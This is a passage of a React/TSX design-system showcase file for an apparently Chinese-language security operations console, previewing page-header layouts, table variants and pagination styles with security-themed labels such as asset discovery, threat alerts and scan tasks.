                setPicks((p) => ({ ...p, pageHeader: '样式 A · 极简单行横排 + 1主2次+更多收纳' }));
                pushToast('capsule', 'success', '已记录页面头部偏好：样式 A（极简单行横排）');
              }}
            />

            <div className="space-y-4">
              {/* 场景 1：资产列表（6 按钮收敛示例） */}
              <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                <div className="flex items-center justify-between text-[11px] text-slate-400 dark:text-slate-500">
                  <span>场景 1 · 多按钮台账页（资产列表：原 6 按钮收敛为「1 主 + 1 次 + 更多」）</span>
                  <span className="font-mono">h-8 (32px) · pb-3</span>
                </div>
                <div className="flex flex-wrap items-center justify-between gap-3 pb-3 border-b border-slate-200/80 dark:border-slate-800">
                  <div className="min-w-0 flex flex-wrap items-baseline gap-x-3 gap-y-1">
                    <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                      资产列表
                    </h4>
                    <span className="text-xs text-slate-500 dark:text-slate-400 truncate max-w-[460px]">
                      主机、容器与云工作负载统一台账 · 风险评分、开放端口与安全域核对
                    </span>
                  </div>
                  <div className="flex items-center gap-2 shrink-0">
                    <AegisButton
                      variant="default"
                      leftIcon={<Plus className="w-3.5 h-3.5" />}
                      onClick={() => pushToast('capsule', 'info', '预览动作：打开新增资产弹框')}
                    >
                      新增资产
                    </AegisButton>
                    <AegisButton
                      variant="primary"
                      leftIcon={<Network className="w-3.5 h-3.5" />}
                      onClick={() => pushToast('capsule', 'info', '预览动作：发起资产发现')}
                    >
                      资产发现
                    </AegisButton>
                    <div className="relative inline-flex">
                      <AegisButton
                        variant={headerPreviewMoreA ? 'subtle' : 'default'}
                        aria-expanded={headerPreviewMoreA}
                        leftIcon={<MoreHorizontal className="w-3.5 h-3.5" />}
                        rightIcon={<ChevronDown className={`w-3 h-3 transition-transform ${headerPreviewMoreA ? 'rotate-180' : ''}`} />}
                        onClick={() => setHeaderPreviewMoreA((v) => !v)}
                      >
                        更多 (4)
                      </AegisButton>
                      {headerPreviewMoreA && (
                        <div className="absolute right-0 top-[calc(100%+6px)] z-30 w-52 rounded-2xl border border-slate-200/90 dark:border-white/[0.12] bg-white/95 dark:bg-[#131C30]/96 backdrop-blur-2xl shadow-[0_18px_40px_-12px_rgba(15,23,42,0.2)] p-1.5 space-y-0.5 text-xs">
                          {[
                            { icon: Ghost, label: '僵尸资产', badge: '6' },
                            { icon: Cpu, label: 'AGENT 安装' },
                            { icon: SlidersHorizontal, label: '字段管理', badge: '4' },
                            { icon: Download, label: '批量操作与导出' },
                          ].map((item) => (
                            <button
                              key={item.label}
                              type="button"
                              onClick={() => {
                                setHeaderPreviewMoreA(false);
                                pushToast('capsule', 'info', `触发收纳操作：${item.label}`);
                              }}
                              className="w-full flex items-center justify-between gap-2 px-3 py-2 rounded-xl text-slate-700 dark:text-slate-200 hover:bg-violet-500/[0.08] dark:hover:bg-white/[0.07] transition-colors cursor-pointer"
                            >
                              <span className="inline-flex items-center gap-2">
                                <item.icon className="w-3.5 h-3.5 text-slate-400" />
                                <span>{item.label}</span>
                              </span>
                              {item.badge && (
                                <span className="font-mono text-[11px] tabular-nums text-slate-400">
                                  {item.badge}
                                </span>
                              )}
                            </button>
                          ))}
                        </div>
                      )}
                    </div>
                  </div>
                </div>
              </div>

              {/* 场景 2：威胁告警（弹框按钮 + 32px 分段周期） */}
              <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                <div className="flex items-center justify-between text-[11px] text-slate-400 dark:text-slate-500">
                  <span>场景 2 · 监测分析页（威胁告警：辅助弹框按钮 + 32px 周期分段切换）</span>
                  <span className="font-mono">h-8 (32px) 等高对齐</span>
                </div>
                <div className="flex flex-wrap items-center justify-between gap-3 pb-3 border-b border-slate-200/80 dark:border-slate-800">
                  <div className="min-w-0 flex flex-wrap items-baseline gap-x-3 gap-y-1">
                    <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                      威胁告警
                    </h4>
                    <span className="text-xs text-slate-500 dark:text-slate-400 truncate max-w-[460px]">
                      漏洞利用与水平/垂直扫描统一聚合监测 · 研判后执行联动处置
                    </span>
                  </div>
                  <div className="flex items-center gap-2 shrink-0">
                    <AegisButton
                      variant="default"
                      className="text-xs px-3"
                      leftIcon={<Activity className="w-3.5 h-3.5 text-violet-600 dark:text-violet-400" />}
                      onClick={() => pushToast('capsule', 'info', '打开流量趋势弹框')}
                    >
                      流量趋势
                    </AegisButton>
                    <AegisTabs
                      variant="segmented"
                      size="compact"
                      value={headerPreviewRange}
                      onChange={(v) => setHeaderPreviewRange(v as typeof headerPreviewRange)}
                      items={[
                        { id: 'today', label: '当天' },
                        { id: '24h', label: '24h' },
                        { id: '7d', label: '7D' },
                        { id: '30d', label: '30D' },
                      ]}
                    />
                  </div>
                </div>
              </div>

              {/* 场景 3：两高一弱 / 攻击面（双按钮 & 无按钮对齐） */}
              <div className="grid grid-cols-1 xl:grid-cols-2 gap-3">
                <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                  <div className="text-[11px] text-slate-400 dark:text-slate-500">
                    场景 3 · 专项治理页（1 次 + 1 主操作）
                  </div>
                  <div className="flex flex-wrap items-center justify-between gap-3 pb-3 border-b border-slate-200/80 dark:border-slate-800">
                    <div className="min-w-0 flex flex-wrap items-baseline gap-x-2.5 gap-y-1">
                      <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                        两高一弱专项治理
                      </h4>
                      <span className="text-xs text-slate-500 dark:text-slate-400 truncate max-w-[220px]">
                        关键漏洞 · 高危端口 · 弱口令闭环
                      </span>
                    </div>
                    <div className="flex items-center gap-2 shrink-0">
                      <AegisButton variant="default" leftIcon={<Download className="w-3.5 h-3.5" />}>
                        导出台账
                      </AegisButton>
                      <AegisButton variant="primary" leftIcon={<Radar className="w-3.5 h-3.5" />}>
                        发起核查
                      </AegisButton>
                    </div>
                  </div>
                </div>

                <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                  <div className="text-[11px] text-slate-400 dark:text-slate-500">
                    场景 4 · 纯浏览页（无操作按钮，基线对齐一致）
                  </div>
                  <div className="flex flex-wrap items-center justify-between gap-3 pb-3 border-b border-slate-200/80 dark:border-slate-800 min-h-[45px]">
                    <div className="min-w-0 flex flex-wrap items-baseline gap-x-2.5 gap-y-1">
                      <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                        攻击面
                      </h4>
                      <span className="text-xs text-slate-500 dark:text-slate-400 truncate max-w-[340px]">
                        IP + 端口维度漏洞、弱口令与公网暴露状态收敛
                      </span>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* 样式 B：标准竖排双行 */}
          <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
            <VariantHeader
              name="样式 B · 标准竖排双行（Editorial Stack）"
              subtitle="主标题在上、描述文字在下方独立成行（mt-1）· 适合长说明文本、配置类及强操作菜单页，彻底避免文字被右侧按钮截断"
              selected={picks.pageHeader.startsWith('样式 B')}
              onPick={() => {
                setPicks((p) => ({ ...p, pageHeader: '样式 B · 标准竖排双行 + 右侧垂直居中收敛' }));
                pushToast('capsule', 'success', '已记录页面头部偏好：样式 B（标准竖排双行）');
              }}
            />

            <div className="space-y-4">
              {/* 互联网暴露面 & NDR 配置 */}
              <div className="grid grid-cols-1 xl:grid-cols-2 gap-3">
                <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                  <div className="text-[11px] text-slate-400 dark:text-slate-500">
                    场景 1 · 互联网暴露面（竖排双行 + 主动作拆分按钮）
                  </div>
                  <div className="flex flex-wrap items-center justify-between gap-3 pb-3.5 border-b border-slate-200/80 dark:border-slate-800">
                    <div className="min-w-0">
                      <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display leading-tight">
                        互联网暴露面
                      </h4>
                      <p className="mt-1 text-xs text-slate-500 dark:text-slate-400">
                        外部可达资产发现、双向 NAT 补盲与风险闭环处置
                      </p>
                    </div>
                    <div className="flex items-center gap-2 shrink-0">
                      <AegisButton variant="default" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                        手动添加
                      </AegisButton>
                      <AegisSplitButton
                        variant="primary"
                        primaryLabel="暴露面发现"
                        primaryIcon={<Radar className="w-3.5 h-3.5" />}
                        onPrimaryClick={() => pushToast('capsule', 'info', '发起暴露面发现')}
                        menuItems={[
                          {
                            id: 'passive',
                            label: '被动流量分析补盲',
                            icon: <Activity className="w-3.5 h-3.5" />,
                            onClick: () => pushToast('capsule', 'info', '同步被动流量暴露面'),
                          },
                          {
                            id: 'active',
                            label: '外部主动测绘任务',
                            icon: <Radar className="w-3.5 h-3.5" />,
                            onClick: () => pushToast('capsule', 'info', '新建外部测绘任务'),
                          },
                        ]}
                      />
                    </div>
                  </div>
                </div>

                <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                  <div className="text-[11px] text-slate-400 dark:text-slate-500">
                    场景 2 · NDR 配置（竖排双行 + 在线态内联提示）
                  </div>
                  <div className="flex flex-wrap items-center justify-between gap-3 pb-3.5 border-b border-slate-200/80 dark:border-slate-800">
                    <div className="min-w-0">
                      <div className="flex items-center gap-2.5">
                        <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display leading-tight">
                          NDR 配置
                        </h4>
                        <span className="inline-flex items-center gap-1.5 text-[11px] font-medium text-emerald-600 dark:text-emerald-400">
                          <span className="w-1.5 h-1.5 rounded-full bg-emerald-500" />
                          <span>流量服务在线</span>
                        </span>
                      </div>
                      <p className="mt-1 text-xs text-slate-500 dark:text-slate-400">
                        配置旁路采集网口、阻断行为参数及扫描检测规则保留策略
                      </p>
                    </div>
                    <div className="flex items-center gap-2 shrink-0">
                      <AegisButton variant="default" leftIcon={<Sparkles className="w-3.5 h-3.5" />}>
                        自动配置
                      </AegisButton>
                      <AegisButton variant="primary">保存配置</AegisButton>
                    </div>
                  </div>
                </div>
              </div>

              {/* 竖排模式下的多按钮列表页示范 */}
              <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                <div className="text-[11px] text-slate-400 dark:text-slate-500">
                  场景 3 · 资产列表（竖排双行 + 右侧垂直居中 + 更多收纳）
                </div>
                <div className="flex flex-wrap items-center justify-between gap-3 pb-3.5 border-b border-slate-200/80 dark:border-slate-800">
                  <div className="min-w-0">
                    <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display leading-tight">
                      资产列表
                    </h4>
                    <p className="mt-1 text-xs text-slate-500 dark:text-slate-400">
                      主机、容器与云工作负载统一台账 · 风险评分、开放端口与安全域全景核对
                    </p>
                  </div>
                  <div className="flex items-center gap-2 shrink-0">
                    <AegisButton variant="default" leftIcon={<Ghost className="w-3.5 h-3.5" />}>
                      僵尸资产 (6)
                    </AegisButton>
                    <AegisButton variant="default" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                      新增资产
                    </AegisButton>
                    <AegisButton variant="primary" leftIcon={<Network className="w-3.5 h-3.5" />}>
                      资产发现
                    </AegisButton>
                    <div className="relative inline-flex">
                      <AegisButton
                        variant={headerPreviewMoreB ? 'subtle' : 'default'}
                        aria-expanded={headerPreviewMoreB}
                        leftIcon={<MoreHorizontal className="w-3.5 h-3.5" />}
                        onClick={() => setHeaderPreviewMoreB((v) => !v)}
                      >
                        更多
                      </AegisButton>
                      {headerPreviewMoreB && (
                        <div className="absolute right-0 top-[calc(100%+6px)] z-30 w-48 rounded-2xl border border-slate-200/90 dark:border-white/[0.12] bg-white/95 dark:bg-[#131C30]/96 backdrop-blur-2xl shadow-[0_18px_40px_-12px_rgba(15,23,42,0.2)] p-1.5 space-y-0.5 text-xs">
                          {['AGENT 安装', '字段管理 (4)', '批量编辑', '导出 CSV'].map((label) => (
                            <button
                              key={label}
                              type="button"
                              onClick={() => {
                                setHeaderPreviewMoreB(false);
                                pushToast('capsule', 'info', `触发操作：${label}`);
                              }}
                              className="w-full text-left px-3 py-2 rounded-xl text-slate-700 dark:text-slate-200 hover:bg-violet-500/[0.08] dark:hover:bg-white/[0.07] transition-colors cursor-pointer"
                            >
                              {label}
                            </button>
                          ))}
                        </div>
                      )}
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* 样式 C：分段胶囊工作台 */}
          <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
            <VariantHeader
              name="样式 C · 一体化工作台工具栏（Integrated Tab-Header）"
              subtitle="左侧「标题 + 核心视图分段 Tab」，右侧「操作按钮」· 省去多余副标题和重分割线，适合交互式画布、扫描任务与流量审计"
              selected={picks.pageHeader.startsWith('样式 C')}
              onPick={() => {
                setPicks((p) => ({ ...p, pageHeader: '样式 C · 一体化工作台工具栏（标题+视图Tab同行）' }));
                pushToast('capsule', 'success', '已记录页面头部偏好：样式 C（一体化工具栏）');
              }}
            />

            <div className="space-y-4">
              {/* 网络流量 */}
              <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                <div className="text-[11px] text-slate-400 dark:text-slate-500">
                  场景 1 · 网络流量（标题 + 分段视图切换 + 右侧操作严格 32px 等高）
                </div>
                <div className="flex flex-wrap items-center justify-between gap-3 pb-2.5 border-b border-slate-200/70 dark:border-white/[0.07]">
                  <div className="flex flex-wrap items-center gap-3 min-w-0">
                    <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                      网络流量
                    </h4>
                    <AegisTabs
                      variant="segmented"
                      size="compact"
                      value={headerPreviewTrafficTab}
                      onChange={(v) => setHeaderPreviewTrafficTab(v as typeof headerPreviewTrafficTab)}
                      items={[
                        { id: 'graph', label: '访问关系', icon: GitBranch, count: 18 },
                        { id: 'raw', label: '原始流量', icon: List, count: 240 },
                      ]}
                    />
                    <span className="hidden lg:inline text-xs text-slate-400 dark:text-slate-500">
                      学习已结束 · 访问关系与五元组检索
                    </span>
                  </div>
                  <div className="flex items-center gap-2 shrink-0">
                    <AegisButton variant="default" leftIcon={<SlidersHorizontal className="w-3.5 h-3.5" />}>
                      学习范围 (8/20)
                    </AegisButton>
                    <AegisButton variant="primary" leftIcon={<Play className="w-3.5 h-3.5" />}>
                      开始学习
                    </AegisButton>
                  </div>
                </div>
              </div>

              {/* 扫描任务 */}
              <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/55 dark:bg-slate-950/35 p-4 space-y-2">
                <div className="text-[11px] text-slate-400 dark:text-slate-500">
                  场景 2 · 扫描任务（标题 + 列表/分组视图切换 + 刷新 + 新建）
                </div>
                <div className="flex flex-wrap items-center justify-between gap-3 pb-2.5 border-b border-slate-200/70 dark:border-white/[0.07]">
                  <div className="flex flex-wrap items-center gap-3 min-w-0">
                    <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                      扫描任务
                    </h4>
                    <AegisTabs
                      variant="segmented"
                      size="compact"
                      value={headerPreviewTaskLayout}
                      onChange={(v) => setHeaderPreviewTaskLayout(v as typeof headerPreviewTaskLayout)}
                      items={[
                        { id: 'table', label: '列表视图', icon: LayoutList },
                        { id: 'group', label: '资产分组', icon: LayoutGrid },
                      ]}
                    />
                  </div>
                  <div className="flex items-center gap-2 shrink-0">
                    <AegisButton variant="default" leftIcon={<RefreshCw className="w-3.5 h-3.5" />}>
                      刷新
                    </AegisButton>
                    <AegisButton variant="primary" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                      新建扫描任务
                    </AegisButton>
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* 样式 D：磨砂玻璃卡片头 */}
          <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
            <VariantHeader
              name="样式 D · 磨砂玻璃通栏头（Floating Glass Header Card）"
              subtitle="将页头本身封装为独立圆角玻璃容器，与下方摘要条、磨砂表格形成统一的卡片节奏；适合希望页面结构更有模块边界感的场景"
              selected={picks.pageHeader.startsWith('样式 D')}
              onPick={() => {
                setPicks((p) => ({ ...p, pageHeader: '样式 D · 磨砂玻璃通栏头（卡片容器形态）' }));
                pushToast('capsule', 'success', '已记录页面头部偏好：样式 D（磨砂玻璃通栏头）');
              }}
            />

            <div className="grid grid-cols-1 xl:grid-cols-2 gap-3">
              {/* 资产列表卡片头 */}
              <div className="rounded-2xl bg-white/92 dark:bg-[#161F33]/88 backdrop-blur-xl border border-slate-200/90 dark:border-white/[0.08] px-4 py-3 flex flex-wrap items-center justify-between gap-3 shadow-[inset_0_1px_0_rgba(255,255,255,0.9),0_4px_16px_-10px_rgba(15,23,42,0.08)] dark:shadow-[inset_0_1px_0_rgba(255,255,255,0.06)]">
                <div className="flex items-center gap-3 min-w-0">
                  <span className="inline-flex h-9 w-9 items-center justify-center rounded-xl bg-violet-500/10 text-violet-600 dark:text-violet-400 border border-violet-500/15 shrink-0">
                    <Server className="w-4 h-4" />
                  </span>
                  <div className="min-w-0">
                    <h4 className="text-[16px] font-semibold tracking-tight text-slate-900 dark:text-white font-display leading-snug">
                      资产列表
                    </h4>
                    <p className="text-[11px] text-slate-500 dark:text-slate-400 truncate">
                      主机、容器与云工作负载台账 · 共 128 台纳管资产
                    </p>
                  </div>
                </div>
                <div className="flex items-center gap-2 shrink-0">
                  <AegisButton variant="default" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                    新增
                  </AegisButton>
                  <AegisButton variant="primary" leftIcon={<Network className="w-3.5 h-3.5" />}>
                    发现
                  </AegisButton>
                  <div className="relative inline-flex">
                    <AegisIconButton
                      label="更多操作"
                      onClick={() => setHeaderPreviewMoreD((v) => !v)}
                    >
                      <MoreHorizontal className="w-4 h-4" />
                    </AegisIconButton>
                    {headerPreviewMoreD && (
                      <div className="absolute right-0 top-[calc(100%+6px)] z-30 w-44 rounded-2xl border border-slate-200/90 dark:border-white/[0.12] bg-white/95 dark:bg-[#131C30]/96 backdrop-blur-2xl shadow-[0_18px_40px_-12px_rgba(15,23,42,0.2)] p-1.5 space-y-0.5 text-xs">
                        {['僵尸资产 (6)', 'AGENT 安装', '字段管理 (4)', '批量操作'].map((label) => (
                          <button
                            key={label}
                            type="button"
                            onClick={() => {
                              setHeaderPreviewMoreD(false);
                              pushToast('capsule', 'info', `触发操作：${label}`);
                            }}
                            className="w-full text-left px-3 py-2 rounded-xl text-slate-700 dark:text-slate-200 hover:bg-violet-500/[0.08] dark:hover:bg-white/[0.07] transition-colors cursor-pointer"
                          >
                            {label}
                          </button>
                        ))}
                      </div>
                    )}
                  </div>
                </div>
              </div>

              {/* 检测规则库卡片头 */}
              <div className="rounded-2xl bg-white/92 dark:bg-[#161F33]/88 backdrop-blur-xl border border-slate-200/90 dark:border-white/[0.08] px-4 py-3 flex flex-wrap items-center justify-between gap-3 shadow-[inset_0_1px_0_rgba(255,255,255,0.9),0_4px_16px_-10px_rgba(15,23,42,0.08)] dark:shadow-[inset_0_1px_0_rgba(255,255,255,0.06)]">
                <div className="flex items-center gap-3 min-w-0">
                  <span className="inline-flex h-9 w-9 items-center justify-center rounded-xl bg-amber-500/10 text-amber-600 dark:text-amber-400 border border-amber-500/15 shrink-0">
                    <ShieldAlert className="w-4 h-4" />
                  </span>
                  <div className="min-w-0">
                    <h4 className="text-[16px] font-semibold tracking-tight text-slate-900 dark:text-white font-display leading-snug">
                      检测规则库
                    </h4>
                    <p className="text-[11px] text-slate-500 dark:text-slate-400 truncate">
                      WAF / IPS 规则协同、模拟流量验证与厂商反馈闭环
                    </p>
                  </div>
                </div>
                <div className="flex items-center gap-2 shrink-0">
                  <AegisButton variant="default" leftIcon={<History className="w-3.5 h-3.5" />}>
                    变更日志 · 24
                  </AegisButton>
                </div>
              </div>
            </div>
          </div>

          {/* 操作按钮过多时的推荐分层策略对照 */}
          <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-3">
            <div className="flex flex-wrap items-baseline justify-between gap-2">
              <h3 className="text-[15px] font-semibold text-slate-900 dark:text-white font-display">
                操作按钮过多时的分层收纳建议（以 6 个以上按钮的页面为例）
              </h3>
              <span className="text-xs text-slate-500 dark:text-slate-400">
                外露按钮不超过 3 个，其余按频次收纳
              </span>
            </div>
            <div className="grid grid-cols-1 md:grid-cols-3 gap-3 text-xs">
              <div className="rounded-xl border border-rose-200/80 dark:border-rose-500/25 bg-rose-50/45 dark:bg-rose-500/[0.06] p-3.5 space-y-1.5">
                <div className="font-semibold text-rose-700 dark:text-rose-300">
                  × 避免：6 按钮直接平铺
                </div>
                <p className="text-[11px] text-slate-600 dark:text-slate-300 leading-relaxed">
                  如同时平铺「僵尸资产」「AGENT 安装」「字段管理」「新增」「发现」「更多」，在 1280px–1440px 屏幕下必将挤占标题或折行成两排，主操作辨识度下降。
                </p>
              </div>
              <div className="rounded-xl border border-emerald-200/80 dark:border-emerald-500/25 bg-emerald-50/45 dark:bg-emerald-500/[0.06] p-3.5 space-y-1.5">
                <div className="font-semibold text-emerald-700 dark:text-emerald-300">
                  ✓ 推荐：1 主 + 1 次 + 更多菜单
                </div>
                <p className="text-[11px] text-slate-600 dark:text-slate-300 leading-relaxed">
                  外层只保留最核心的「资产发现（主）」和「新增资产（次）」，将「僵尸资产」「AGENT 安装」「字段管理」「导出/批量」收纳进「更多 (4) ▾」菜单。
                </p>
              </div>
              <div className="rounded-xl border border-violet-200/80 dark:border-violet-500/25 bg-violet-50/45 dark:bg-violet-500/[0.06] p-3.5 space-y-1.5">
                <div className="font-semibold text-violet-700 dark:text-violet-300">
                  ✓ 推荐：同类合并为拆分按钮
                </div>
                <p className="text-[11px] text-slate-600 dark:text-slate-300 leading-relaxed">
                  若多个操作同属一类目标（如「被动流量分析」「主动测绘」同属发现能力），合并为「暴露面发现 ▾」拆分按钮，既减少按钮数量又保持语义清晰。
                </p>
              </div>
            </div>
          </div>
            </div>
          )}
        </section>
      )}

      {/* 01. TABLE (5 styles) */}
      {showSection('table') && (
        <section className="space-y-5">
          <SectionHeading
            index="01"
            title="表格组件（Table · 5 种形态）"
            description="悬浮磨砂、高密运维、网格分隔、可展开详情行及独立浮雕行卡片"
            pickedLabel={picks.table}
          />
          <div className="flex flex-wrap items-center justify-between gap-3">
            <AegisTabs
              variant="segmented"
              value={tableVariantPreview}
              onChange={(v) => setTableVariantPreview(v)}
              items={[
                { id: 'glass', label: '悬浮磨砂' },
                { id: 'dense', label: '高密运维' },
                { id: 'bordered', label: '网格分隔' },
                { id: 'expandable', label: '手风琴展开行' },
                { id: 'card-rows', label: '独立浮雕行' },
              ]}
            />
            <AegisButton
              variant="subtle"
              leftIcon={<Check className="w-3.5 h-3.5" />}
              onClick={() =>
                setPicks((p) => ({
                  ...p,
                  table: tableVariantPreview,
                }))
              }
            >
              设为表格首选
            </AegisButton>
          </div>

          {/* 悬浮磨砂行高与操作列规则即时切换 */}
          <div className="flex flex-wrap items-center justify-between gap-3">
            {tableVariantPreview === 'glass' ? (
              <AegisTabs
                variant="pill-outline"
                value={String(glassRowLines)}
                onChange={(v) => setGlassRowLines(v === '1' ? 1 : 2)}
                items={[
                  { id: '1', label: `单行固定 ${AEGIS_GLASS_TABLE_SPEC.singleLineHeightPx}px` },
                  { id: '2', label: `双行固定 ${AEGIS_GLASS_TABLE_SPEC.doubleLineHeightPx}px` },
                ]}
              />
            ) : (
              <div />
            )}
            <AegisTabs
              variant="pill-outline"
              value={tableActionMode}
              onChange={(v) => setTableActionMode(v)}
              items={[
                { id: 'button', label: '操作 ≤3：按钮平铺' },
                { id: 'collapsed', label: '操作 >3：全部收起' },
              ]}
            />
          </div>

          <AegisTable
            variant={tableVariantPreview}
            rowLines={glassRowLines}
            columns={tableColumns}
            data={sortedRows}
            rowKey={(r) => r.id}
            rowActions={tableRowActions}
            selectable={tableVariantPreview !== 'dense'}
            selectedKeys={selectedRows}
            onToggleRow={(k) =>
              setSelectedRows((prev) =>
                prev.includes(k) ? prev.filter((item) => item !== k) : [...prev, k]
              )
            }
            onToggleAll={() =>
              setSelectedRows((prev) =>
                prev.length === sortedRows.length ? [] : sortedRows.map((r) => r.id)
              )
            }
            onRowClick={
              tableVariantPreview === 'card-rows' || tableVariantPreview === 'glass'
                ? (row) =>
                    setSelectedRows((prev) =>
                      prev.includes(row.id)
                        ? prev.filter((item) => item !== row.id)
                        : [...prev, row.id]
                    )
                : undefined
            }
            sortKey={sortKey}
            sortOrder={sortOrder}
            onSort={handleSort}
            renderExpanded={(row) => (
              <div className="grid grid-cols-1 sm:grid-cols-3 gap-4 text-xs">
                <div>
                  <span className="text-slate-400">关联容器实例</span>
                  <p className="font-mono text-slate-900 dark:text-slate-100 mt-0.5">
                    {row.host}-pod-7f8a
                  </p>
                </div>
                <div>
                  <span className="text-slate-400">最近风险事件</span>
                  <p className="text-slate-800 dark:text-slate-200 mt-0.5">
                    检测到非常规端口异常握手连接
                  </p>
                </div>
                <div className="sm:text-right">
                  <AegisButton
                    variant="outline"
                    onClick={() => openDrawer('md')}
                  >
                    进入研判抽屉
                  </AegisButton>
                </div>
              </div>
            )}
          />

          {/* 悬浮磨砂表格高度与操作列设计规范说明 */}
          <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.07] bg-white/60 dark:bg-white/[0.025] px-4 py-3 grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 text-xs">
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">表头固定高度</p>
              <p className="mt-0.5 font-mono font-semibold text-slate-900 dark:text-slate-100">
                {AEGIS_GLASS_TABLE_SPEC.headerHeightPx}px（h-10）
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">单行内容固定高度</p>
              <p className="mt-0.5 font-mono font-semibold text-slate-900 dark:text-slate-100">
                {AEGIS_GLASS_TABLE_SPEC.singleLineHeightPx}px（h-12 · 纯单行字段）
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">双行内容固定高度</p>
              <p className="mt-0.5 font-mono font-semibold text-slate-900 dark:text-slate-100">
                {AEGIS_GLASS_TABLE_SPEC.doubleLineHeightPx}px（h-16 · 主副双行字段）
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">内置操作列展示规范</p>
              <p className="mt-0.5 font-medium text-slate-800 dark:text-slate-200">
                ≤ {AEGIS_GLASS_TABLE_SPEC.inlineActionMaxCount} 项按钮平铺 · &gt;{' '}
                {AEGIS_GLASS_TABLE_SPEC.inlineActionMaxCount} 项全部收起
              </p>
            </div>
          </div>
        </section>
      )}

      {showSection('list-filter') && (
        <ListFilterSpec
          selected={picks.listFilter === LIST_FILTER_PICK}
          onPick={() => {
            setPicks((prev) => ({ ...prev, listFilter: LIST_FILTER_PICK }));
            pushToast('capsule', 'success', '已记录列表过滤偏好：方案一（清透磨砂独立区）');
          }}
        />
      )}

      {/* 02. PAGINATION (6 styles) */}
      {showSection('pagination') && (
        <section className="space-y-5">
          <SectionHeading
            index="02"
            title="分页组件（Pagination · 6 种形态）"
            description="极光胶囊、极光胶囊长条、极简线性、紧凑运维、大按钮区间导览及流式加载更多"
            pickedLabel={picks.pagination}
          />
          <div className="space-y-4">
            <div className="p-5 rounded-2xl bg-white/70 dark:bg-slate-900/60 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 A：极光胶囊分页（Capsule）"
                subtitle="呼应顶部胶囊导航的磨砂底盘，紫色立体高亮页码"
                selected={picks.pagination === 'capsule（极光胶囊）'}
                onPick={() => setPicks((p) => ({ ...p, pagination: 'capsule（极光胶囊）' }))}
              />
              <AegisPagination
                variant="capsule"
                currentPage={capsulePage}
                totalPages={12}
                onPageChange={setCapsulePage}
              />
            </div>

            <div className="p-5 rounded-2xl bg-white/70 dark:bg-slate-900/60 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 B：极光胶囊长条分页（Capsule Bar）"
                subtitle="通栏分布形态，左侧展示总条数，右侧以同款极光胶囊样式提供每页条数选择，并增加首末页双箭头图标按钮"
                selected={picks.pagination === 'capsule-bar（极光胶囊长条）'}
                onPick={() =>
                  setPicks((p) => ({ ...p, pagination: 'capsule-bar（极光胶囊长条）' }))
                }
              />
              <AegisPagination
                variant="capsule-bar"
                currentPage={capsuleBarPage}
                totalPages={Math.max(1, Math.ceil(248 / capsuleBarPageSize))}
                totalItems={248}
                pageSize={capsuleBarPageSize}
                onPageChange={setCapsuleBarPage}
                onPageSizeChange={(size) => {
                  setCapsuleBarPageSize(size);
                  setCapsuleBarPage(1);
                }}
              />
            </div>

            <div className="p-5 rounded-2xl bg-white/70 dark:bg-slate-900/60 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 C：极简线性分页（Minimal）"
                subtitle="无外框轻量化排版，底部紫色指示线搭配统计摘要"
                selected={picks.pagination === 'minimal（极简线性）'}
                onPick={() => setPicks((p) => ({ ...p, pagination: 'minimal（极简线性）' }))}
              />
              <AegisPagination
                variant="minimal"
                currentPage={minimalPage}
                totalPages={12}
                totalItems={248}
                onPageChange={setMinimalPage}
              />
